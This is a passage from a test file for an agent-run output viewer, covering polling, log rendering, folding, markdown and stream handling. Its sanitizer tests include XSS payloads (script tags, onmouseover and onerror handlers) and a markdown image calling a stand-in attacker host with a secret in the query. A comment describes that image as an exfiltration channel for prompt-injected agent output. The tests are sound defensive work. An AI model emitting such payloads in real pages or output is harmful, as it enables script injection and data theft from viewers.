const settle = () => new Promise((resolve) => realSetTimeout(resolve, 0));
// The run ends while the backfill is slow: the stream reports "done" before the snapshot lands.
resumed.emit('output', 'last');
resumed.emit('done', '{}');
out.closedOnDone = resumed.closed;
out.beforeBackfill = texts();
release({ lines: ['first'], total: 1 });
await settle(); await settle();
out.afterBackfill = texts();
// The page still counts the run as live, so the viewer polls it on from line 0 (its first read is in flight).
release({ lines: ['first', 'last'], times: [null, null], total: 2, seq: 2 });
await settle(); await settle();
out.pollingContinues = timers.length === 1;
// The agent then leaves memory (seq is null) and an idle read comes back: the chain must end there.
globalThis.__onFetch = () => Promise.resolve({ lines: [], times: [], total: 2, seq: null });
timers[timers.length - 1].fn();
await settle(); await settle();
out.timersAfterIdleRead = timers.length - 1;
process.stdout.write(JSON.stringify(out));
"""

_LOG_BACKFILL_FAILS_SCENARIO = r"""
let backfills = 0;
let resolvePoll;
globalThis.__onFetch = (url) => {
  if (!url.includes('/output?since=0')) return Promise.reject(new Error('offline'));
  backfills++;
  if (backfills === 1) return Promise.reject(new Error('backfill failed'));
  return new Promise((resolve) => { resolvePoll = resolve; });
};

await openRunLive();
FakeEventSource.all[0].emit('output', 'before-hide');
out.before = texts();
doc.hidden = true; fire();
doc.hidden = false; fire();
const resumed = FakeEventSource.all[1];
resumed.emit('connected', '{}');
resumed.emit('output', 'held-line');
await tick(); await tick();
out.streamClosed = resumed.closed;
out.afterFailure = texts();
out.fetchesAfterFailure = backfills;
resolvePoll({ lines: ['all-1', 'all-2'], total: 2 });
await tick();
out.afterPoll = texts();
// The poll chain reschedules itself and the stub rejects its next fetch, so end the process explicitly.
process.stdout.write(JSON.stringify(out), () => process.exit(0));
"""


# The shared row renderer, driven against FakePane: write times, the time column rule, folding, escaping, re-attaching
# to a rebuilt pane and following the tail.
_OUTPUT_RENDERER_SCENARIO = r"""
const iso = (sec) => new Date(Date.UTC(2026, 10, 1, 12, 0, sec)).toISOString();
const labels = (pane) => [...pane.html.matchAll(/<span class="out-time">([^<]*)<\/span>/g)].map((m) => m[1] !== '');

const equal = new FakePane(); const rEqual = sovaOutputRenderer(); rEqual.setTarget(equal);
rEqual.replace(['a', 'b', 'c'], [iso(0), iso(0), iso(0)]);
out.equalTimesColumn = equal.classes.has('out-has-times');

const legacy = new FakePane(); const rLegacy = sovaOutputRenderer(); rLegacy.setTarget(legacy);
rLegacy.replace(['a', 'b'], [null, null]);
out.legacyColumn = legacy.classes.has('out-has-times');
out.legacyHtmlMentionsNull = /null|NaN|Invalid/.test(legacy.html);
rLegacy.append('bad', 'not a date');
out.badTimeHtml = /null|NaN|Invalid/.test(legacy.html);

const mixed = new FakePane(); const rMixed = sovaOutputRenderer(); rMixed.setTarget(mixed);
rMixed.replace(['old 1', 'old 2', 'new'], [iso(0), iso(0), iso(30)]);
out.mixedColumn = mixed.classes.has('out-has-times');
out.mixedLabels = labels(mixed);

const live = new FakePane(); const rLive = sovaOutputRenderer(); rLive.setTarget(live);
rLive.append('one', iso(0)); rLive.append('two', iso(0));
out.liveBefore = live.classes.has('out-has-times');
rLive.append('three', iso(5));
out.liveAfter = live.classes.has('out-has-times');
out.liveLabels = labels(live);

// Folding: a same-kind block collapses once it passes 20 lines, whatever its kind; shorter blocks stay open.
const blockOf = (texts, secs) => {
  const pane = new FakePane(); const r = sovaOutputRenderer(); r.setTarget(pane);
  texts.forEach((t, i) => r.append(t, iso(secs === undefined ? 0 : secs)));
  return { pane, r };
};
const tools = (n) => Array.from({ length: n }, (_, i) => '[Bash] cmd ' + i);
const foldState = (pane) => pane.folds.map((f) => (
  { count: f.count.textContent, open: f.el.open, folded: f.classes.has('out-folded') }));
out.foldOne = foldState(blockOf(tools(1)).pane);
out.foldNineteen = foldState(blockOf(tools(19)).pane);
out.foldTwenty = foldState(blockOf(tools(20)).pane);
out.foldTwentyFive = foldState(blockOf(tools(25)).pane);
out.foldTextLines = foldState(blockOf(Array.from({ length: 25 }, (_, i) => 'prose ' + i)).pane);
const logLine = (i) => '2026-11-01T12:00:00Z [info     ] event k=' + i;
out.foldLogLines = foldState(blockOf(Array.from({ length: 22 }, (_, i) => logLine(i))).pane);

const grown = blockOf(tools(21));
const grownFold = grown.pane.folds[0];
const chunksBefore = grown.pane.chunks.length;
grown.r.append('[Grep] last one', iso(0));
out.foldLast = grownFold.last.textContent;
out.foldCountGrown = grownFold.count.textContent;
out.foldGrewInPlace = grown.pane.chunks.length === chunksBefore && grown.pane.folds[0] === grownFold;
grownFold.el.open = true;
grown.r.append('[Grep] after the reader opened it', iso(0));
out.readerToggleKept = grownFold.el.open;
out.foldBodyHasEveryRow = textsOf(grownFold.body).length;

const mixedKinds = blockOf(['prose', '[Bash] ls', 'more prose']);
out.mixedKindBlocks = mixedKinds.pane.folds.length;

const errs = blockOf(tools(3));
errs.r.append('[tool error] boom', iso(3));
errs.r.append('ERROR: boom again', iso(4));
errs.r.append('[Edit] f.py', iso(5));
out.foldsAfterErrors = errs.pane.folds.length;
out.visibleOutsideFold = errs.pane.chunks.filter((c) => typeof c === 'string').map((h) => /out-error/.test(h));
out.foldBodyTexts = textsOf(errs.pane.folds[0].body);

// A structlog line is its own kind, with its level coloured.
const logged = blockOf(['2026-11-01T12:00:00Z [info     ] event key=v']);
out.logKind = /out-row out-log/.test(logged.pane.html);
out.logPlainText = /out-row out-text/.test(blockOf(['plain']).pane.html);

// SOVA logs through stderr, so the line carries the [stderr] prefix: it is still a log line, an error-level one is an
// error row that stays visible outside a folded stderr run, and unstructured stderr text stays a stderr line.
out.stderrLogKind = /out-row out-log/.test(blockOf(['[stderr] 2026-11-23T12:00:00Z [info     ] event k=v']).pane.html);
out.stdoutLogKind = /out-row out-log/.test(blockOf(['[stdout] 2026-11-23T12:00:00Z [warning  ] event k=v']).pane.html);
out.stderrTraceKind = /out-row out-stderr/.test(blockOf(['[stderr] Traceback (most recent call last):']).pane.html);
const stderrRun = blockOf(Array.from({ length: 25 }, (_, i) => '[stderr] Traceback line ' + i));
stderrRun.r.append('[stderr] 2026-11-23T12:00:00Z [error    ] boom k=v', iso(0));
out.stderrRunFolds = foldState(stderrRun.pane);
const outside = stderrRun.pane.chunks.filter((c) => typeof c === 'string');
out.stderrErrorVisible = outside.map((h) => /out-row out-error/.test(h));

// A plain error line a process wrote to stderr carries the prefix too: it is still an error row, outside the fold.
const stderrPlain = blockOf(Array.from({ length: 25 }, (_, i) => '[stderr] trace ' + i));
stderrPlain.r.append('[stderr] ERROR: boom', iso(0));
stderrPlain.r.append('[stderr] [ERROR] bracketed boom', iso(1));
out.stderrPlainFolds = foldState(stderrPlain.pane);
out.stderrPlainErrorsVisible = stderrPlain.pane.chunks
  .filter((c) => typeof c === 'string').map((h) => /out-row out-error/.test(h));

// A row after a folded block is labelled even in the same second: the block hides its rows, so the reader sees no
// clock for that second. A row after a short, visible run is not.
const allLabels = (pane) => [...pane.html.matchAll(/<span class="out-time">([^<]*)<\/span>/g)].map((m) => m[1] !== '');
const afterFold = new FakePane(); const rAfter = sovaOutputRenderer(); rAfter.setTarget(afterFold);
rAfter.append('start', iso(0)); tools(22).forEach((t) => rAfter.append(t, iso(0))); rAfter.append('after', iso(0));
out.labelAfterFold = allLabels(afterFold).slice(-1)[0];
const afterShort = new FakePane(); const rShort = sovaOutputRenderer(); rShort.setTarget(afterShort);
rShort.append('start', iso(0)); rShort.append('[Bash] ls', iso(0)); rShort.append('after', iso(0));
out.labelsAfterShortRun = allLabels(afterShort);

// A held run is capped: the oldest lines go, a marker says how many, and the run's total is still known.
const capped = new FakePane(); const rCap = sovaOutputRenderer(); rCap.setTarget(capped);
for (let i = 0; i < 5600; i++) rCap.append('line ' + i, iso(0));
out.cappedHeld = rCap.count();
out.cappedTotal = rCap.total();
out.cappedMarker = /\d+ earlier lines not shown/.exec(capped.html)?.[0] ?? null;
out.cappedFirstKept = textsOf(capped.folds[0].body)[0];
const bigRead = new FakePane(); const rBig = sovaOutputRenderer(); rBig.setTarget(bigRead);
rBig.replace(Array.from({ length: 5200 }, (_, i) => 'r' + i), null);
out.bigReadHeld = rBig.count();
out.bigReadTotal = rBig.total();

// A read that only extends what is held draws just the new lines: the fold the reader opened stays open and the
// pane is not cleared. Following the tail is decided before a redraw, not forced by it.
const ext = new FakePane(); const rExt = sovaOutputRenderer(); rExt.setTarget(ext);
const base = Array.from({ length: 25 }, (_, i) => 'p' + i);
rExt.replace(base, null);
const extFold = ext.folds[0];
extFold.el.open = true;
rExt.replace(base.concat(['p25']), null);
out.extendKeepsFold = ext.folds[0] === extFold && extFold.el.open === true;
out.extendRows = textsOf(ext).length;
const scrolled = new FakePane(); scrolled.scrollHeight = 1000; scrolled.clientHeight = 100; scrolled.scrollTop = 200;
const rScrolled = sovaOutputRenderer(); rScrolled.setTarget(scrolled);
rScrolled.replace(['a', 'b'], null);
out.redrawKeepsScroll = scrolled.scrollTop;
rScrolled.replace(['c'], null);
out.rewriteKeepsScroll = scrolled.scrollTop;
scrolled.scrollTop = 900;
rScrolled.replace(['d', 'e'], null);
out.redrawAtBottomFollows = scrolled.scrollTop;

const escaped = new FakePane(); const rEsc = sovaOutputRenderer(); rEsc.setTarget(escaped);
rEsc.append('<script>alert(1)</script> & "q"', iso(0));
out.escaped = escaped.html;

const first = new FakePane(); const second = new FakePane(); const third = new FakePane();
const rAttach = sovaOutputRenderer();
rAttach.setTarget(first); rAttach.append('a', iso(0)); rAttach.append('b', iso(1));
rAttach.setTarget(second);
rAttach.append('c', iso(2));
rAttach.setTarget(null); rAttach.append('d', iso(3));
rAttach.setTarget(third);
out.attached = [textsOf(first), textsOf(second), textsOf(third)];
out.attachedCount = rAttach.count();

const away = new FakePane(); away.scrollHeight = 1000; away.clientHeight = 100; away.scrollTop = 0;
const rTail = sovaOutputRenderer(); rTail.setTarget(away);
rTail.append('x', iso(0));
out.scrolledUpStays = away.scrollTop;
away.scrollTop = 900;
rTail.append('y', iso(1));
out.atBottomFollows = away.scrollTop;

// A rebuilt pane carries a placeholder: an empty read already landed clears it, a read still in flight keeps it.
const emptyRead = new FakePane(); emptyRead.chunks.push('Loading...');
const rEmpty = sovaOutputRenderer(); rEmpty.replace([], []); rEmpty.setTarget(emptyRead);
out.emptyReadPane = emptyRead.html;
const unread = new FakePane(); unread.chunks.push('Loading...');
const rUnread = sovaOutputRenderer(); rUnread.setTarget(unread);
out.unreadPane = unread.html;

// ---- Readable rows (#1557) ----
const rowPane = () => {
  const pane = new FakePane(); const r = sovaOutputRenderer(); r.setTarget(pane);
  return { pane, r };
};
const rawTexts = (pane) => [...pane.html.matchAll(/<span class="out-text">([\s\S]*?)<\/span><\/div>/g)]
  .map((m) => m[1]);
const logAt = (ts, lvl, rest) => '[stderr] ' + ts + ' [' + lvl.padEnd(8) + '] ' + rest;

// A structlog line naming its zone drops its own time: the time column is the only clock.
const sl = rowPane();
sl.r.append(logAt('2026-11-01T12:00:00Z', 'warning',
  'llm.fallback.advance category=LLMTimeoutError error="timed out after 9s"'), iso(0));
const slText = rawTexts(sl.pane)[0];
const localClock = (isoTime) => {
  const d = new Date(isoTime);
  return [d.getHours(), d.getMinutes(), d.getSeconds()].map((n) => String(n).padStart(2, '0')).join(':');
};
out.structNoClock = !/2026-11-01|\d\d:\d\d:\d\d/.test(slText.replace(/<[^>]*>/g, ''));
out.zonedTimeTooltip = new RegExp('data-tooltip="logged ' + localClock('2026-11-01T12:00:00Z') + '"').test(slText);
// A legacy row (no write time) keeps the time its log line carries in the time column, marked as a logged time, so an
// old run's log lines are not left with no clock anywhere; the column is shown for it.
const legacyLog = rowPane();
legacyLog.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'a k=1'), null);
legacyLog.r.append('[stderr] 2026-11-01T12:00:07 [info     ] b k=2', null);
legacyLog.r.append('plain text', null);
out.legacyLogTimes = [...legacyLog.pane.html.matchAll(/<span class="out-time"([^>]*)>([^<]*)<\/span>/g)]
  .map((m) => [m[2], /logged time/.test(m[1])]);
out.legacyLogExpected = localClock('2026-11-01T12:00:00Z');
out.legacyLogColumn = legacyLog.pane.classes.has('out-has-times');
out.structBadge = /out-lvl out-lvl-warning"[^>]*>WARN</.test(slText);
out.structRowWarn = /out-row out-log out-warn/.test(sl.pane.html);
out.structChips = [
  /<span class="out-k">category<\/span>LLMTimeoutError/.test(slText), /timed out after 9s/.test(slText),
];
out.structNoStreamTag = !/out-stream/.test(slText);
// A time that names no zone is dropped from the text too: the time column is the one clock, and the logged time
// survives only in the badge's tooltip.
const nz = rowPane();
nz.r.append('[stderr] 2026-11-01T12:00:00 [info     ] event k=v', iso(0));
const nzText = rawTexts(nz.pane)[0];
out.naiveTimeDropped = !/out-stream/.test(nzText) && !/12:00:00/.test(nzText.replace(/<[^>]*>/g, ''));
out.naiveTimeTooltip = /data-tooltip="logged 2026-11-01T12:00:00 \(no zone\)"/.test(nzText);
out.naiveTimeNoLabel = (nz.pane.html.match(/out-cluster/g) || []).length;
// A context that is not only key=value pairs stays one string, so nothing is lost.
const odd = rowPane();
odd.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'event k=v stray words'), iso(0));
out.oddContext = /out-ctx">k=v stray words</.test(rawTexts(odd.pane)[0]);

// A log line written long after the time it carries starts one labelled group; on-time lines end it.
const rp = rowPane();
rp.r.append('plain', iso(0));
rp.r.append(logAt('2026-11-01T11:30:00Z', 'info', 'a k=1'), iso(2));
rp.r.append('[stderr] Traceback (most recent call last):', iso(2));
rp.r.append(logAt('2026-11-01T11:30:05Z', 'info', 'b k=2'), iso(3));
rp.r.append(logAt('2026-11-01T12:00:10Z', 'info', 'c k=3'), iso(10));
rp.r.append(logAt('2026-11-01T11:00:00Z', 'info', 'd k=4'), iso(15));
const clusters = [...rp.pane.html.matchAll(/<div class="out-cluster">([^<]*)<\/div>/g)].map((m) => m[1]);
out.clusterCount = clusters.length;
out.clusterLate = clusters.map((c) => /\(([^)]*) late\)/.exec(c)?.[1]);
const ontime = rowPane();
ontime.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'a k=1'), iso(5));
out.onTimeClusters = (ontime.pane.html.match(/out-cluster/g) || []).length;
const early = rowPane();
early.r.append(logAt('2026-11-01T13:00:00Z', 'info', 'a k=1'), iso(0));
early.r.append(logAt('2026-11-01T13:00:01Z', 'info', 'b k=2'), iso(1));
early.r.append(logAt('2026-11-01T11:00:00Z', 'info', 'c k=3'), iso(2));
out.futureLogClusters = [...early.pane.html.matchAll(/<div class="out-cluster">([^<]*)<\/div>/g)].map((m) => m[1]);
// The boundary: a line exactly a minute off is on time, one more second is not.
const edge = rowPane();
edge.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'a k=1'), iso(60));
out.replayAtSixty = (edge.pane.html.match(/out-cluster/g) || []).length;
edge.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'b k=2'), iso(61));
out.replayAtSixtyOne = (edge.pane.html.match(/out-cluster/g) || []).length;
const unknownTime = rowPane();
unknownTime.r.append(logAt('2026-11-01T11:00:00Z', 'info', 'a k=1'), null);
out.unknownTimeClusters = (unknownTime.pane.html.match(/out-cluster/g) || []).length;

// A pause of a minute or more between rows is a divider that names its length; a shorter one is not.
const gp = rowPane();
gp.r.append('a', iso(0)); gp.r.append('b', iso(30));
out.shortPauseGaps = (gp.pane.html.match(/out-gap/g) || []).length;
gp.r.append('c', iso(304));
out.gapTexts = [...gp.pane.html.matchAll(/<div class="out-gap"><span>([^<]*)<\/span><\/div>/g)].map((m) => m[1]);
// A pause inside a same-kind run ends the block, so the divider sits outside every block and a fold never hides it.
const gb = rowPane();
tools(25).forEach((t, i) => gb.r.append(t, iso(i)));
gb.r.append('[Bash] after the pause', iso(200));
tools(25).forEach((t, i) => gb.r.append(t, iso(201 + i)));
const gapOutside = gb.pane.chunks.filter((c) => typeof c === 'string' && c.includes('out-gap')).length;
out.gapInBlock = [gb.pane.folds.map((f) => (f.body.html.match(/out-gap/g) || []).length), gapOutside];
out.gapSplitFolds = foldState(gb.pane);
// The boundary: a pause of exactly a minute is no divider, one of 61 seconds is.
const ge60 = rowPane();
ge60.r.append('a', iso(0)); ge60.r.append('b', iso(60));
out.gapAtSixty = (ge60.pane.html.match(/out-gap/g) || []).length;
ge60.r.append('c', iso(121));
out.gapAtSixtyOne = (ge60.pane.html.match(/out-gap/g) || []).length;
const ge = rowPane();
ge.r.append('[Bash] one', iso(0)); ge.r.append('ERROR: boom', iso(3700));
out.gapBeforeError = /quiet for 1h 1m<\/span><\/div><div class="out-row out-error/.test(ge.pane.html);
const gl = rowPane();
gl.r.append('a', null); gl.r.append('b', iso(0)); gl.r.append('c', null);
out.legacyGaps = (gl.pane.html.match(/out-gap/g) || []).length;
const go = rowPane();
go.r.append('a', iso(100)); go.r.append('stamped earlier', iso(0)); go.r.append('c', iso(130));
out.outOfOrderGaps = (go.pane.html.match(/out-gap/g) || []).length;

// Agent prose with a markdown signal is rendered as markdown; nothing else is.
const mdOptions = [];
globalThis.renderMarkdown = (t, o) => { mdOptions.push(o); return '<p>MD(' + t.length + ')</p>'; };
const md = rowPane();
md.r.append('Staged `two` changes', iso(0));
md.r.append('- a list item', iso(0));
md.r.append('plain sentence without any signal', iso(0));
md.r.append('[Bash] echo `x`', iso(0));
md.r.append('[stderr] `x` on stderr', iso(0));
md.r.append(logAt('2026-11-01T12:00:00Z', 'info', 'event k=`v`'), iso(0));
md.r.append('[tool error] bad `x`', iso(0));
md.r.append('[Note] check the migration', iso(0));
const mdRows = rawTexts(md.pane);
out.mdRendered = mdRows.map((h) => h.indexOf('<div class="out-md">') === 0);
const link = rowPane();
link.r.append('See [the docs](https://example.com/x) first', iso(0));
link.r.append('an array [1, 2] (and a note)', iso(0));
out.mdLink = rawTexts(link.pane).map((h) => h.indexOf('<div class="out-md">') === 0);
out.mdProseRowClass = /out-row out-text out-prose/.test(md.pane.html);
out.mdUntrusted = mdOptions.length > 0 && mdOptions.every((o) => o && o.untrusted === true);
out.plainRowClass = /out-row out-text"/.test(md.pane.html);
delete globalThis.renderMarkdown;
const nomd = rowPane();
nomd.r.append('Staged `two` <b>changes</b>', iso(0));
out.noMarkdownLibrary = rawTexts(nomd.pane)[0];

// Tool calls: a name chip by group and the argument, escaped.
const tl = rowPane();
['[Bash] ls', '[Edit] a.py', '[Grep] x', '[Agent] go', '[mcp__sova__sova_status] {}', '[tool]', '[Read] <b>f</b>']
  .forEach((t) => tl.r.append(t, iso(0)));
const tlRows = tl.pane.folds[0].body;
const tlTexts = rawTexts(tlRows);
out.toolClasses = tlTexts.map((h) => /out-chip (out-tool-\w+)/.exec(h)?.[1]);
out.toolNoArg = !/out-arg/.test(tlTexts[5]);
out.toolArgEscaped = /<span class="out-arg">&lt;b&gt;f&lt;\/b&gt;<\/span>/.test(tlTexts[6]);
const note = rowPane();
note.r.append('[Note] check the migration', iso(0));
out.proseBracketLiteral = rawTexts(note.pane)[0];

// A folded stderr block summarises with its last line, without the stream prefix.
const sf = rowPane();
Array.from({ length: 22 }, (_, i) => '[stderr] trace ' + i).forEach((t) => sf.r.append(t, iso(0)));
out.stderrFoldLast = sf.pane.folds[0].last.textContent;

// A folded block holding a traceback summarises with its exception line, even when stderr printed more after it.
const tb = rowPane();
[
  ...Array.from({ length: 16 }, (_, i) => '[stderr] collecting ' + i),
  '[stderr] Traceback (most recent call last):',
  '[stderr]   File "/repo/sova/cli/app.py", line 12, in <module>',
  '[stderr]     main()',
  '[stderr]   File "/repo/sova/cli/app.py", line 9, in main',
  '[stderr]     raise ValueError("bad value for --limit")',
  '[stderr] ValueError: bad value for --limit',
  '[stderr] make: *** [check] Error 1',
].forEach((t) => tb.r.append(t, iso(0)));
out.tracebackFold = foldState(tb.pane);
out.tracebackFoldLast = tb.pane.folds[0].last.textContent;
// The exception line is found by position, not by its name's suffix: a bare Exception, a name with no Error suffix,
// a chained traceback and an asyncio TaskGroup exception group all summarise with their own exception line.
const traceFold = (trace) => {
  const pane = rowPane();
  [...Array.from({ length: 18 }, (_, i) => '[stderr] collecting ' + i), ...trace, '[stderr] make: *** [check] Error 1']
    .forEach((t) => pane.r.append(t, iso(0)));
  return pane.pane.folds[0].last.textContent;
};
out.tracebackVariants = [
  traceFold([
    '[stderr] Traceback (most recent call last):',
    '[stderr]   File "/repo/x.py", line 3, in <module>',
    '[stderr]     raise',
    '[stderr] Exception: boom',
  ]),
  traceFold([
    '[stderr] Traceback (most recent call last):',
    '[stderr]   File "/repo/x.py", line 3, in fetch',
    '[stderr]     resp = client.get(url)',
    '[stderr] httpx.ReadTimeout: timed out',
  ]),
  traceFold([
    '[stderr] Traceback (most recent call last):',
    '[stderr]   File "/repo/x.py", line 3, in <module>',
    '[stderr]     next(it)',
    '[stderr] StopIteration',
  ]),
  traceFold([
    '[stderr] Traceback (most recent call last):',
    '[stderr]   File "/repo/x.py", line 3, in <module>',
    '[stderr]     int("x")',
    '[stderr] ValueError: invalid literal',
    '[stderr] ',
    '[stderr] During handling of the above exception, another exception occurred:',
    '[stderr] ',
    '[stderr] Traceback (most recent call last):',
    '[stderr]   File "/repo/x.py", line 5, in <module>',
    '[stderr]     raise RuntimeError("wrapped")',
    '[stderr] RuntimeError: wrapped',
  ]),
  traceFold([
    '[stderr]   + Exception Group Traceback (most recent call last):',
    '[stderr]   |   File "/repo/x.py", line 9, in <module>',
    '[stderr]   |     asyncio.run(main())',
    '[stderr]   | ExceptionGroup: unhandled errors in a TaskGroup (1 sub-exception)',
    '[stderr]   +-+---------------- 1 ----------------',
    '[stderr]     | Traceback (most recent call last):',
    '[stderr]     |   File "/repo/x.py", line 4, in worker',
    '[stderr]     |     raise',
    '[stderr]     | ValueError: boom',
    '[stderr]     +------------------------------------',
  ]),
];

// A chain of slow tool calls a minute or more apart never folds: each call keeps its own row and the divider before
// the next says how long it ran (the trade-off documented on sovaOutputRenderer()).
const slow = rowPane();
tools(25).forEach((t, i) => slow.r.append(t, iso(i * 90)));
out.slowChain = {
  folded: slow.pane.folds.filter((f) => f.classes.has('out-folded')).length,
  blocks: slow.pane.folds.length,
  gaps: (slow.pane.html.match(/out-gap/g) || []).length,
};

// The real core/markdown.js renderMarkdown(), with a stand-in marked that passes inline HTML through as the real one
// does and a stand-in DOMPurify that records its input and strips what the real one strips: agent prose carrying an
// onerror handler or a script reaches the pane only through the sanitizer.
const purified = [];
const purifyConfigs = [];
const hooks = [];
globalThis.marked = {
  use() {},
  // Turns a markdown image and link into the <img> and <a> marked emits; everything else passes through, inline HTML
  // included.
  parse: (t) => '<p>' + t.replace(/!\[([^\]]*)\]\(([^)\s]+)\)/g, '<img src="$2" alt="$1">')
    .replace(/\[([^\]]*)\]\(([^)\s]+)\)/g, '<a href="$2">$1</a>') + '</p>',
  parseInline: (t) => t,
};
globalThis.DOMPurify = {
  addHook(name, fn) { hooks.push([name, fn]); },
  removeHook(name, fn) {
    const i = hooks.findIndex(([n, f]) => n === name && f === fn);
    if (i >= 0) hooks.splice(i, 1);
  },
  sanitize(html, config) {
    purified.push(html);
    purifyConfigs.push(config);
    let clean = html.replace(/<script\b[\s\S]*?<\/script>/gi, '')
      .replace(/\s+on\w+=(?:"[^"]*"|'[^']*'|[^\s>]+)/gi, '');
    if (config && config.FORBID_TAGS.includes('img')) clean = clean.replace(/<img\b[^>]*>/gi, '');
    // The link hook as the real afterSanitizeAttributes call would apply it to each anchor.
    for (const [name, fn] of hooks) {
      if (name !== 'afterSanitizeAttributes') continue;
      clean = clean.replace(/<a href="([^"]*)">/g, (m, href) => {
        const attrs = { href };
        fn({ tagName: 'A', hasAttribute: (k) => k in attrs, setAttribute: (k, v) => { attrs[k] = v; } });
        return '<a ' + Object.entries(attrs).map(([k, v]) => k + '="' + v + '"').join(' ') + '>';
      });
    }
    return clean;
  },
};
(0, eval)(fs.readFileSync(path.join(staticDir, 'js', 'core', 'markdown.js'), 'utf8'));
const xss = rowPane();
xss.r.append('Run `x` <b onmouseover=alert(1)>hi</b> <img src=x onerror=alert(3)> <script>alert(2)</script>', iso(0));
const xssHtml = xss.pane.html;
out.xssSanitizerSawPayload = purified.some((h) => h.includes('onmouseover=alert(1)') && h.includes('<script>'));
out.xssPaneClean = !/onmouseover|onerror|<script|<img/i.test(xssHtml) && /out-md/.test(xssHtml);
// A markdown image in agent prose would make every viewer's browser fetch its URL on render (an exfiltration channel
// for prompt-injected output): it becomes a link that opens a new tab, and no <img> reaches the pane.
const img = rowPane();
img.r.append('See ![x](https://attacker.example/?d=secret) and [docs](https://example.com/d) `now`', iso(0));
const imgHtml = img.pane.html;
out.imgNoImage = !/<img/i.test(imgHtml);
out.imgAsLink = imgHtml.includes(
  '<a href="https://attacker.example/?d=secret" target="_blank" rel="noopener noreferrer">x</a>');
out.linkNewTab = imgHtml.includes(
  '<a href="https://example.com/d" target="_blank" rel="noopener noreferrer">docs</a>');
out.untrustedConfig = purifyConfigs.length > 0 && purifyConfigs.every((c) => c && c.FORBID_TAGS.includes('img'));
out.hooksRemoved = hooks.length;
delete globalThis.renderMarkdown; delete globalThis.marked; delete globalThis.DOMPurify;
process.stdout.write(JSON.stringify(out));
"""

# The shared stream helper without the Work page: a JSON output event, a finished run read once, several instances on
# one page, re-attaching a rebuilt pane, and stop() releasing everything.
_OUTPUT_STREAM_SCENARIO = r"""
const realSetTimeout = setTimeout;
const settle = () => new Promise((resolve) => realSetTimeout(resolve, 0));
const timers = [];
const cleared = [];
globalThis.setTimeout = (fn, ms) => { timers.push({ fn, ms }); return timers.length; };
globalThis.clearTimeout = (id) => { cleared.push(id); };
const fetches = [];
globalThis.__run21 = [];
const bigLines = Array.from({ length: 6000 }, (_, i) => 'big ' + i);
// A live run past the 5000-line deque: the snapshot is the last 5000 of 6000 lines written.
const evictedLines = Array.from({ length: 5000 }, (_, i) => 'ev ' + (i + 1000));
globalThis.__onFetch = (url) => {
  fetches.push(url);
  if (url.includes('/agents/41/')) return Promise.resolve({ lines: bigLines, total: 6000, seq: null });
  if (url.includes('/agents/31/')) {
    return Promise.resolve({ lines: evictedLines, times: [], total: 5000, seq: 6000 });
  }
  if (url.includes('/agents/21/')) {
    const n = globalThis.__run21.length;
    return Promise.resolve({ lines: globalThis.__run21, times: [], total: n, seq: n });
  }
  if (url.includes('/runs/9/') || url.includes('/agents/9/')) {
    const times = ['2026-11-01T12:00:00+00:00', null];
    return Promise.resolve({ lines: ['done a', 'done b'], times, total: 2, seq: null });
  }
  return Promise.resolve({ lines: [], times: [], total: 0, seq: 0 });
};
const allTexts = (pane) => pane.chunks.flatMap(
  (c) => (typeof c === 'string' ? textsOf({ html: c }) : allTexts(c.body)));
const visibilityListeners = () => docListeners.filter(([t]) => t === 'visibilitychange').length;

// A finished run is read once and never rescheduled; its null time renders no clock.
const paneDone = new FakePane(); const rDone = sovaOutputRenderer(); rDone.setTarget(paneDone);
const sDone = sovaOutputStream(rDone);
sDone.start(9, 'done');
await settle(); await settle();
out.finishedFetches = fetches.length;
out.finishedTexts = textsOf(paneDone);
out.finishedTimers = timers.length;
out.finishedEventSources = FakeEventSource.all.length;
sDone.ensure(9, 'done');
await settle();
out.finishedEnsureFetches = fetches.length;
sDone.stop();

// A paused run still streams.
const paneLive = new FakePane(); const rLive = sovaOutputRenderer(); rLive.setTarget(paneLive);
const sLive = sovaOutputStream(rLive);
sLive.start(5, 'paused');
out.pausedUsesStream = FakeEventSource.all.length === 1
  && FakeEventSource.all[0].url.endsWith('/agents/5/output/stream');
const esLive = FakeEventSource.all[0];
esLive.emit('connected', '{"seq": 0}');
await settle(); await settle();
const wire = { time: '2026-11-01T12:00:00+00:00', text: 'line with\nnewline and \\ backslash' };
esLive.emit('output', JSON.stringify(wire));
out.jsonEventTexts = textsOf(paneLive);
out.jsonEventHasTimeSpan = /<span class="out-time">\d\d:\d\d:\d\d<\/span>/.test(paneLive.html);

// A second instance on the same page owns its own stream and pane.
const paneOther = new FakePane(); const rOther = sovaOutputRenderer(); rOther.setTarget(paneOther);
const sOther = sovaOutputStream(rOther);
sOther.start(6, 'running');
const esOther = FakeEventSource.all[1];
esOther.emit('connected', '{"seq": 0}');
await settle(); await settle();
esOther.emit('output', 'only on the other pane');
out.panes = [textsOf(paneLive).length, textsOf(paneOther)];
out.listeners = visibilityListeners();

// Re-attaching a rebuilt pane keeps the stream and the lines.
const rebuilt = new FakePane();
rLive.setTarget(rebuilt);
sLive.ensure(5, 'running');
out.eventSourcesAfterEnsure = FakeEventSource.all.length;
out.rebuiltTexts = textsOf(rebuilt);

// stop() closes the stream and removes its listener, and leaves the other instance alone.
sLive.stop();
out.stoppedClosed = esLive.closed;
out.otherClosed = esOther.closed;
out.listenersAfterStop = visibilityListeners();
out.runIdAfterStop = sLive.runId();
sOther.stop();
out.listenersAfterBoth = visibilityListeners();

// A live run whose stream failed over to polling: once the page learns the run finished, the next read is the last.
const paneFall = new FakePane(); const rFall = sovaOutputRenderer(); rFall.setTarget(paneFall);
const sFall = sovaOutputStream(rFall);
sFall.start(11, 'running');
const sourcesBeforeFinish = FakeEventSource.all.length;
FakeEventSource.all[sourcesBeforeFinish - 1].onerror();
await settle(); await settle();
const fallbackPoll = timers[timers.length - 1];
sFall.ensure(11, 'done');
const timersBeforeLastRead = timers.length;
const fetchesBeforeLastRead = fetches.length;
fallbackPoll.fn();
await settle(); await settle();
out.finishedFallbackReads = fetches.length - fetchesBeforeLastRead;
out.finishedFallbackReschedules = timers.length - timersBeforeLastRead;
out.finishedFallbackNewSources = FakeEventSource.all.length - sourcesBeforeFinish;
sFall.stop();

// The server ends the stream of a run the page still considers live: the lines stay, the run is read on by polling
// from where it left off, and ensure() (every step expansion calls it) neither clears nor reopens anything.
const paneEnd = new FakePane(); const rEnd = sovaOutputRenderer(); rEnd.setTarget(paneEnd);
